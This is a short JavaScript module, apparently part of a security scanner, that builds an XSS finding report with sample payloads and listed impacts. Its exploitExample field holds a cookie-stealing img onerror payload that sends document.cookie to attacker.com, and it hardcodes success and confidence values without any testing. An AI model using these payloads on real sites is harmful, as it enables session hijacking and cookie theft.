module.exports = function xssAttack(issue) {
  return {
    type: "XSS",
    source: issue.source || "unknown",
    payloads: [
      "<script>alert(1)</script>",
      "<img src=x onerror=alert(1)>",
      "<script>fetch('/cookie')</script>"
    ],
    simulations: [
      "Session hijacking",
      "Cookie theft",
      "User redirection"
    ],
    impact: [
      "Session Hijacking",
      "Credential Theft",
      "Malware Distribution"
    ],
    attackVector: "DOM",
    exploitExample: "<img src=x onerror=\"fetch('http://attacker.com/steal?cookie='+document.cookie)\">",
    requiresUserInteraction: true,
    success: true,
    severity: issue.severity || "Medium",
    confidence: 0.9
  };
};
